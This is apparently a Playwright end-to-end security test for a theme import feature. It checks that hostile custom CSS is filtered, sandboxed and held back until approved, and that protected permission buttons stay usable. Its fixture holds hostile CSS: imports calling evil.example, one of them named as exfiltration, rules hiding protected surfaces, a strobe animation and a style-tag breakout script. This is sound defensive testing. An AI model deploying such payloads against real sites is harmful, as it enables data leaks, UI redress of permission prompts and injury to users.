/* global document, getComputedStyle, window */
/**
 * Playwright end-to-end browser proof for Wave 4B Custom CSS security boundary & UI:
 * 1. Imports a hostile theme package via Settings > General > Appearance gallery.
 *    Filters CSS using the real Python `agentos.themes.css_filter.filter_theme_css`.
 * 2. Applies the theme while CSS is pending and proves NOTHING pending enters the real app
 *    (no `<link data-orin-theme-css>`, no button style change, protected surfaces intact).
 * 3. Opens CSS approval from the gallery pending banner -> verifies `<ProtectedSurface>`,
 *    `<OrinProtectedSeal />`, original CSS display, affected parts, removed items, and
 *    `iframe[sandbox="allow-same-origin"]` (strictly WITHOUT `allow-scripts`).
 * 4. Approves CSS -> proves `<link rel="stylesheet" data-orin-theme-css>` mounts immediately
 *    AFTER `<style id="orin-custom-theme">`, legitimate rules apply, and protected surfaces stay isolated.
 * 5. Opens `/chats/conv-equiv-code` (real pending permission dock) at 1000x560, 390x700, and 640x400
 *    and proves `document.elementFromPoint` hits the permission buttons cleanly (Red Team Finding 1 & 2).
 * 6. Verifies `prefers-reduced-motion: reduce` stops `::before` animations (Red Team Finding 5).
 * 7. Mutates the theme's CSS text -> proves status reverts to `pending` and `<link data-orin-theme-css>`
 *    disappears immediately.
 * 8. Proves ZERO external network requests (only localhost / 127.0.0.1) and zero page errors.
 *
 * Usage (cwd = frontend): node tests/equivalence/theme-css.mjs
 */
import { Buffer } from 'node:buffer'
import { execFileSync } from 'node:child_process'
import console from 'node:console'
import crypto from 'node:crypto'
import fs from 'node:fs'
import path from 'node:path'
import process from 'node:process'
import { fileURLToPath, URL } from 'node:url'
import { chromium } from 'playwright'
import { CODE_CONV_ID, installEquivalenceMocks } from '../../scripts/css-equivalence/mocks.mjs'
import { resolveScreens } from '../../scripts/css-equivalence/screens.mjs'
import { startViteServer } from '../../scripts/css-equivalence/server.mjs'

const __dirname = path.dirname(fileURLToPath(import.meta.url))
const FRONTEND_ROOT = path.resolve(__dirname, '..', '..')
const REPO_ROOT = path.resolve(FRONTEND_ROOT, '..')

function resolvePythonExecutable() {
  const winVenv = path.join(REPO_ROOT, '.venv', 'Scripts', 'python.exe')
  if (fs.existsSync(winVenv)) return winVenv
  const unixVenv = path.join(REPO_ROOT, '.venv', 'bin', 'python')
  if (fs.existsSync(unixVenv)) return unixVenv
  return process.platform === 'win32' ? 'python' : 'python3'
}

const PYTHON_BIN = resolvePythonExecutable()

function runRealPythonCssFilter(cssText, themeId, etag) {
  const script = [
    'import json, sys',
    'from agentos.themes.css_filter import filter_theme_css',
    'payload = json.loads(sys.stdin.read())',
    'res = filter_theme_css(payload["css"], payload["theme_id"], etag=payload["etag"])',
    'print(json.dumps(res.to_check_dict()))',
  ].join('\n')
  const stdout = execFileSync(PYTHON_BIN, ['-c', script], {
    cwd: REPO_ROOT,
    input: JSON.stringify({ css: cssText, theme_id: themeId, etag }),
    encoding: 'utf-8',
    maxBuffer: 4 * 1024 * 1024,
  })
  return JSON.parse(stdout)
}

function findFallbackChromiumExecutable() {
  const roots = [
    process.env.PLAYWRIGHT_BROWSERS_PATH,
    process.env.LOCALAPPDATA ? path.join(process.env.LOCALAPPDATA, 'ms-playwright') : null,
  ].filter(Boolean)

  for (const root of roots) {
    if (!fs.existsSync(root)) continue
    const dirs = fs
      .readdirSync(root)
      .filter((name) => name.startsWith('chromium-'))
      .sort()
      .reverse()
    for (const dir of dirs) {
      const candidates = [
        path.join(root, dir, 'chrome-win64', 'chrome.exe'),
        path.join(root, dir, 'chrome-win', 'chrome.exe'),
        path.join(root, dir, 'chrome-linux', 'chrome'),
      ]
      for (const candidate of candidates) {
        if (fs.existsSync(candidate)) return candidate
      }
    }
  }
  return undefined
}

async function launchChromium() {
  try {
    return await chromium.launch({ channel: 'msedge' })
  } catch {
    try {
      return await chromium.launch()
    } catch (err) {
      const fallback = findFallbackChromiumExecutable()
      if (!fallback) throw err
      return await chromium.launch({ executablePath: fallback })
    }
  }
}

const HOSTILE_CSS = [
  '@import url("https://evil.example/exfil.css");',
  'orin-button { border-radius: 19px; }',
  'orin-card { background-image: url("https://evil.example/bg.png"); position: fixed !important; }',
  '[data-orin-protected] { display: none !important; opacity: 0; }',
  'orin-app { padding: 24px; border: 8px solid #000000; }',
  'orin-composer { padding: 24px; border: 8px solid #000000; }',
  'orin-app::before { content: ""; padding: 24px; border: 8px solid #000000; }',
  'orin-app::after { content: ""; padding: 24px; border: 8px solid #000000; }',
  'orin-tool-card::before, orin-tool-card::after { background: #000000; padding: 24px; border: 8px solid #000000; }',
  '@keyframes strobe {',
  '  0%, 4% { background-color: #000000; }',
  '  5%, 9% { background-color: #ffffff; }',
  '  50% { background-color: #111111; }',
  '  100% { background-color: #000000; }',
  '}',
  'orin-card::before { content: ""; animation: strobe 1s linear infinite; }',
  '</style><script>window.__orinCssPwned = true;</script>',
].join('\n')

const UPDATED_CSS = 'orin-button { border-radius: 11px; }\n'

const HOSTILE_THEME_DOC = {
  schemaVersion: 1,
  name: 'Pacote Hostil CSS',
  author: 'RedTeam',
  description: 'Pacote com ataques de CSS livre',
  variants: {
    dark: {
      palette: {
        background: '#0f111a',
        surface: '#171a26',
        text: '#f3f5fc',
        accent: '#6c8cff',
      },
    },
    light: {
      palette: {
        background: '#f7f8fc',
        surface: '#ffffff',
        text: '#161925',
        accent: '#2b59c3',
      },
    },
  },
}

function sha256Hex(text) {
  return crypto.createHash('sha256').update(text, 'utf-8').digest('hex')
}

async function installCssTestRoutes(page) {
  const themes = new Map()
  let activeState = {
    revision: 1,
    use_theme_layout: true,
    refs: { general: null, chat: null, code: null, pulse: null },
    themes: {},
    missing: [],
  }

  function summarize(rec) {
    const cssStatus = !rec.css ? 'none' : rec.approvedSha === rec.cssSha ? 'approved' : 'pending'
    return {
      id: rec.id,
      ref: `custom:${rec.id}`,
      name: rec.theme.name,
      author: rec.theme.author ?? '',
      description: rec.theme.description ?? '',
      variants: Object.keys(rec.theme.variants),
      preview: {
        dark: rec.theme.variants.dark.palette,
        light: rec.theme.variants.light.palette,
      },
      etag: rec.etag,
      updated_at: rec.updatedAt,
      has_draft: false,
      css: cssStatus,
    }
  }

  function detailize(rec) {
    return {
      ...summarize(rec),
      theme: rec.theme,
      assets: {},
      css_sha256: rec.css ? rec.cssSha : null,
      draft: null,
    }
  }

  function rebuildActiveThemes() {
    const map = {}
    for (const ref of Object.values(activeState.refs)) {
      if (typeof ref === 'string' && ref.startsWith('custom:')) {
        const rec = themes.get(ref.slice('custom:'.length))
        if (rec) map[ref] = detailize(rec)
      }
    }
    activeState.themes = map
  }

  await page.route('**/v1/themes**', async (route) => {
    const req = route.request()
    const method = req.method().toUpperCase()
    const url = new URL(req.url())
    const pathname = url.pathname

    if (pathname === '/v1/themes/active') {
      if (method === 'PUT') {
        const body = req.postDataJSON() ?? {}
        activeState.revision += 1
        if (body.refs) activeState.refs = { ...activeState.refs, ...body.refs }
        if (typeof body.use_theme_layout === 'boolean') {
          activeState.use_theme_layout = body.use_theme_layout
        }
        rebuildActiveThemes()
        await route.fulfill({ json: activeState })
        return
      }
      rebuildActiveThemes()
      await route.fulfill({ json: activeState })
      return
    }

    if (pathname === '/v1/themes') {
      await route.fulfill({
        json: {
          themes: Array.from(themes.values()).map(summarize),
          presets: [],
          limits: { themes: 100 },
        },
      })
      return
    }

    if (pathname === '/v1/themes/import' && method === 'POST') {
      const id = 'thm_hostile_pkg'
      const rec = {
        id,
        theme: HOSTILE_THEME_DOC,
        css: HOSTILE_CSS,
        cssSha: sha256Hex(HOSTILE_CSS),
        approvedSha: null,
        etag: sha256Hex('etag-1'),
        updatedAt: '2026-12-23T12:00:00Z',
      }
      themes.set(id, rec)
      await route.fulfill({ status: 201, json: detailize(rec) })
      return
    }

    const match = /^\/v1\/themes\/([^/]+)(\/.*)?$/.exec(pathname)
    if (!match) {
      await route.fallback()
      return
    }
    const themeId = decodeURIComponent(match[1])
    const sub = match[2] ?? ''
    const rec = themes.get(themeId)
    if (!rec) {
      await route.fulfill({ status: 404, json: { error: { code: 'theme_not_found', message: 'Not found' } } })
      return
    }

    if (sub === '' && method === 'GET') {
      await route.fulfill({ json: detailize(rec) })
      return
    }

    if (sub === '/css/source' && method === 'GET') {
      await route.fulfill({
        status: 200,
        headers: {
          'Content-Type': 'application/json',
          'X-Content-Type-Options': 'nosniff',
          'Cache-Control': 'no-store',
        },
        body: JSON.stringify({ css: rec.css, css_sha256: rec.css ? rec.cssSha : null }),
      })
      return
    }

    if (sub === '/css/check' && method === 'POST') {
      const body = req.postDataJSON() ?? {}
      const isInline = typeof body.css === 'string'
      const targetCss = isInline ? body.css : rec.css
      const checked = runRealPythonCssFilter(targetCss, rec.id, rec.etag)
      if (!isInline) {
        checked.source = targetCss
      }
      await route.fulfill({
        status: 200,
        headers: {
          'Content-Type': 'application/json',
          'X-Content-Type-Options': 'nosniff',
          'Cache-Control': 'no-store',
        },
        body: JSON.stringify(checked),
      })
      return
    }

    if (sub === '/css/approve' && method === 'POST') {
      const body = req.postDataJSON() ?? {}
      if (body.css_sha256 !== rec.cssSha) {
        await route.fulfill({
          status: 409,
          json: {
            error: {
              code: 'theme_conflict',
              message: 'CSS hash mismatch',
              current_css_sha256: rec.cssSha,
            },
          },
        })
        return
      }
      rec.approvedSha = rec.cssSha
      activeState.revision += 1
      rebuildActiveThemes()
      await route.fulfill({ json: detailize(rec) })
      return
    }

    if (sub === '/css' && method === 'GET') {
      if (!rec.css || rec.approvedSha !== rec.cssSha) {
        await route.fulfill({
          status: 404,
          json: { error: { code: 'theme_css_not_approved', message: 'Not approved' } },
        })
        return
      }
      const filtered = runRealPythonCssFilter(rec.css, rec.id, rec.etag)
      await route.fulfill({
        status: 200,
        headers: {
          'Content-Type': 'text/css; charset=utf-8',
          'X-Content-Type-Options': 'nosniff',
        },
        body: filtered.filtered_css,
      })
      return
    }

    await route.fallback()
  })

  return {
    mutatePublishedCss(themeId, nextCss) {
      const rec = themes.get(themeId)
      if (!rec) throw new Error(`Missing theme ${themeId}`)
      rec.css = nextCss
      rec.cssSha = sha256Hex(nextCss)
      rec.etag = sha256Hex(`etag-${rec.cssSha}`)
      activeState.revision += 1
      rebuildActiveThemes()
    },
  }
}

const [settingsGeneralScreen] = resolveScreens(['settings-general'])
const server = await startViteServer({ root: FRONTEND_ROOT })
const browser = await launchChromium()
const failures = []

try {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } })
  const page = await context.newPage()
  const pageErrors = []
  const externalRequests = []

  page.on('pageerror', (err) => pageErrors.push(err.message))
  page.on('request', (req) => {
    const rawUrl = req.url()
    if (rawUrl.startsWith('data:') || rawUrl.startsWith('about:') || rawUrl.startsWith('blob:')) return
    try {
      const parsed = new URL(rawUrl)
      if (parsed.hostname !== '127.0.0.1' && parsed.hostname !== 'localhost') {
        externalRequests.push(rawUrl)
      }
    } catch {
      externalRequests.push(rawUrl)
    }
  })

  await installEquivalenceMocks(page)
  const backend = await installCssTestRoutes(page)

  // 1. Open Settings > General and import the hostile package
  await settingsGeneralScreen.open(page, server.url)
  await page.locator('[data-testid="theme-gallery"]').waitFor({ state: 'visible', timeout: 25_000 })

  const fileInput = page.locator('input[type="file"]').first()
  await fileInput.setInputFiles({
    name: 'hostile.orintheme',
    mimeType: 'application/zip',
    buffer: Buffer.from('PK\x05\x06' + '\0'.repeat(18), 'binary'),
  })

  await page.locator('[data-testid="theme-import-pending-css"]').waitFor({ state: 'visible', timeout: 10_000 })

  // Apply the imported theme (still pending CSS!)
  const hostileCard = page.locator('[data-testid="theme-card-thm_hostile_pkg"]')
  await hostileCard.waitFor({ state: 'visible', timeout: 10_000 })
  await hostileCard.locator('[data-testid="theme-card-apply"]').click()
  await page.waitForFunction(
    () => document.documentElement.hasAttribute('data-custom-theme'),
    undefined,
    { timeout: 10_000 },
  )

  // 2. Prove NOTHING pending entered the real app
  const beforeApprove = await page.evaluate(() => {
    const links = document.head.querySelectorAll('link[data-orin-theme-css]')
    const btn = document.querySelector('[data-testid="theme-gallery-create"]')
    return {
      linkCount: links.length,
      buttonRadius: btn ? getComputedStyle(btn).borderRadius : null,
      pwned: Boolean(window.__orinCssPwned),
    }
  })
  if (beforeApprove.linkCount !== 0) {
    failures.push(`Expected 0 theme CSS links while pending, got ${beforeApprove.linkCount}`)
  }
  if (beforeApprove.buttonRadius === '19px') {
    failures.push('Pending CSS rule (border-radius: 19px) leaked into app before approval')
  }
  if (beforeApprove.pwned) {
    failures.push('Script payload executed before approval')
  }

  // 3. Open protected approval dialog from gallery pending CSS banner
  await page.locator('[data-testid="theme-import-review-css"]').click()
  const dialog = page.locator('[data-testid="theme-css-approval-dialog"]')
  await dialog.waitFor({ state: 'visible', timeout: 10_000 })

  const dialogCheck = await page.evaluate(() => {
    const el = document.querySelector('[data-testid="theme-css-approval-dialog"]')
    const seal = el?.querySelector('[data-testid="orin-protected-seal"]')
    const iframe = el?.querySelector('[data-testid="theme-css-approval-preview"]')
    const source = el?.querySelector('[data-testid="theme-css-approval-source"]')
    const removed = el?.querySelectorAll('[data-testid="theme-css-approval-removed-item"]') ?? []
    const iframeScripts = iframe?.contentDocument?.querySelectorAll('script').length ?? -1
    return {
      hasProtected: Boolean(el?.hasAttribute('data-orin-protected')),
      hasSeal: Boolean(seal),
      sandbox: iframe?.getAttribute('sandbox') ?? '',
      hasSource: Boolean(source?.textContent?.includes('orin-button { border-radius: 19px; }')),
      removedCount: removed.length,
      iframeScripts,
      pwned: Boolean(window.__orinCssPwned),
    }
  })

  if (!dialogCheck.hasProtected) failures.push('Approval dialog missing data-orin-protected')
  if (!dialogCheck.hasSeal) failures.push('Approval dialog missing OrinProtectedSeal')
  if (dialogCheck.sandbox !== 'allow-same-origin' || dialogCheck.sandbox.includes('allow-scripts')) {
    failures.push(`Preview iframe sandbox invalid: ${JSON.stringify(dialogCheck.sandbox)}`)
  }
  if (!dialogCheck.hasSource) failures.push('Approval dialog did not render original CSS source')
  if (dialogCheck.removedCount < 5) {
    failures.push(`Expected hostile declarations to be listed as removed, got ${dialogCheck.removedCount}`)
  }
  if (dialogCheck.iframeScripts !== 0) {
    failures.push(`Preview iframe unexpectedly contained ${dialogCheck.iframeScripts} <script> tags`)
  }
  if (dialogCheck.pwned) failures.push('Script executed during approval preview')

  // 4. Approve CSS -> verify <link data-orin-theme-css> mounts right after <style id="orin-custom-theme"> and applies
  const confirmBtn = page.locator('[data-testid="theme-css-approval-confirm"]')
  await confirmBtn.waitFor({ state: 'visible', timeout: 10_000 })
  await confirmBtn.click()
  await dialog.waitFor({ state: 'hidden', timeout: 10_000 })

  await page.waitForFunction(
    () => {
      const link = document.head.querySelector('link[data-orin-theme-css]')
      const btn = document.querySelector('[data-testid="theme-gallery-create"]')
      return Boolean(link && btn && getComputedStyle(btn).borderRadius === '19px')
    },
    undefined,
    { timeout: 10_000 },
  )

  const afterApprove = await page.evaluate(() => {
    const styleEl = document.getElementById('orin-custom-theme')
    const links = Array.from(document.head.querySelectorAll('link[data-orin-theme-css]'))
    const btn = document.querySelector('[data-testid="theme-gallery-create"]')
    return {
      linkCount: links.length,
      href: links[0]?.getAttribute('href') ?? '',
      rightAfterStyle: Boolean(styleEl && styleEl.nextElementSibling === links[0]),
      buttonRadius: btn ? getComputedStyle(btn).borderRadius : null,
      pwned: Boolean(window.__orinCssPwned),
    }
  })

  if (afterApprove.linkCount !== 1) failures.push(`Expected 1 CSS link after approval, got ${afterApprove.linkCount}`)
  if (!afterApprove.rightAfterStyle) {
    failures.push('<link data-orin-theme-css> is not placed immediately after <style id="orin-custom-theme">')
  }
  if (!afterApprove.href.includes('/v1/themes/thm_hostile_pkg/css?v=')) {
    failures.push(`Unexpected CSS link href: ${afterApprove.href}`)
  }
  if (afterApprove.buttonRadius !== '19px') {
    failures.push(`Expected approved CSS border-radius 19px, got ${afterApprove.buttonRadius}`)
  }
  if (afterApprove.pwned) failures.push('Script executed after approval')

  // 5. Open code conversation with pending permission dock and verify elementFromPoint at 1000x560, 390x700, and 640x400
  await page.goto(`${server.url}/chats/${CODE_CONV_ID}`, { waitUntil: 'domcontentloaded', timeout: 60_000 })
  await page.locator('[data-orin-protected]').first().waitFor({ state: 'visible', timeout: 25_000 })

  // Verify reduced-motion stops ::before animations too (Red Team Finding 5)
  await page.emulateMedia({ reducedMotion: 'reduce' })
  await page.waitForTimeout(100)
  const reducedMotionOk = await page.evaluate(() => {
    const card = document.querySelector('.unified-hub__card, .approval-card, .code-tool-call-block, .tool-card')
    if (!card) return true
    const pseudo = getComputedStyle(card, '::before')
    return pseudo.animationName === 'none'
  })
  if (!reducedMotionOk) {
    failures.push('prefers-reduced-motion: reduce did not disable ::before animation')
  }
  await page.emulateMedia({ reducedMotion: 'no-preference' })

  const viewports = [
    { width: 1000, height: 560 },
    { width: 390, height: 700 },
    { width: 640, height: 400 },
  ]
  for (const vp of viewports) {
    await page.setViewportSize(vp)
    await page.waitForTimeout(150)

    const hitReport = await page.evaluate(() => {
      const dockButtons = Array.from(
        document.querySelectorAll(
          '.code-perm-dock [data-orin-protected] button, [data-orin-protected].code-perm-dock-wrap button, [data-orin-protected] .approval-card__submit, [data-orin-protected] .approval-card__decline, [data-orin-protected] button[data-testid*="perm"], [data-orin-protected] button[data-testid*="allow"], [data-orin-protected] button[data-testid*="deny"]',
        ),
      ).filter((el) => {
        const style = getComputedStyle(el)
        const rect = el.getBoundingClientRect()
        return style.display !== 'none' && style.visibility !== 'hidden' && rect.width > 0 && rect.height > 0
      })

      // Fallback: any visible button inside the permission dock / approval card protected surface
      const targets =
        dockButtons.length > 0
          ? dockButtons
          : Array.from(document.querySelectorAll('[data-orin-protected] button')).filter((el) => {
              const style = getComputedStyle(el)
              const rect = el.getBoundingClientRect()
              return style.display !== 'none' && style.visibility !== 'hidden' && rect.width > 0 && rect.height > 0
            })

      const results = []
      for (const btn of targets.slice(0, 6)) {
        btn.scrollIntoView({ block: 'nearest', inline: 'nearest' })
        const rect = btn.getBoundingClientRect()
        const cx = Math.floor(rect.left + rect.width / 2)
        const cy = Math.floor(rect.top + rect.height / 2)
        const inViewport = cx >= 0 && cy >= 0 && cx <= window.innerWidth && cy <= window.innerHeight
        const hit = inViewport ? document.elementFromPoint(cx, cy) : null
        const hitOk = Boolean(hit && (hit === btn || btn.contains(hit)))
        const borderRadius = getComputedStyle(btn).borderRadius
        results.push({
          text: (btn.textContent ?? '').trim().slice(0, 32),
          cx,
          cy,
          inViewport,
          hitOk,
          hitTag: hit?.tagName ?? null,
          borderRadius,
        })
      }
      return { count: targets.length, results }
    })

    if (hitReport.count === 0) {
      failures.push(`[${vp.width}x${vp.height}] No visible protected permission buttons found on screen`)
    }
    for (const item of hitReport.results) {
      if (!item.inViewport || !item.hitOk) {
        failures.push(
          `[${vp.width}x${vp.height}] Permission button ${JSON.stringify(item.text)} failed elementFromPoint: ${JSON.stringify(item)}`,
        )
      }
      if (item.borderRadius === '19px') {
        failures.push(
          `[${vp.width}x${vp.height}] Protected permission button ${JSON.stringify(item.text)} received theme CSS border-radius 19px`,
        )
      }
    }
  }

  // 6. Change CSS text -> reverts to pending -> <link data-orin-theme-css> MUST vanish immediately
  await page.setViewportSize({ width: 1440, height: 900 })
  backend.mutatePublishedCss('thm_hostile_pkg', UPDATED_CSS)
  await settingsGeneralScreen.open(page, server.url)
  await page.locator('[data-testid="theme-gallery"]').waitFor({ state: 'visible', timeout: 25_000 })

  await page.waitForFunction(
    () => document.head.querySelectorAll('link[data-orin-theme-css]').length === 0,
    undefined,
    { timeout: 10_000 },
  )

  const pendingBadgeVisible = await page
    .locator('[data-testid="theme-card-thm_hostile_pkg"] [data-testid="theme-badge-css-pending"]')
    .isVisible()
  if (!pendingBadgeVisible) {
    failures.push('After CSS text changed, pending CSS badge did not reappear on the theme card')
  }

  if (externalRequests.length > 0) {
    failures.push(`External network requests detected: ${externalRequests.join(', ')}`)
  }
  if (pageErrors.length > 0) {
    failures.push(`Page errors: ${pageErrors.join(' | ')}`)
  }

  await context.close()
} finally {
  await browser.close()
  await server.stop()
}

if (failures.length > 0) {
  console.error('theme-css equivalence FAILED:\n' + failures.map((f) => `  - ${f}`).join('\n'))
  process.exit(1)
}

console.log('theme-css equivalence PASSED')
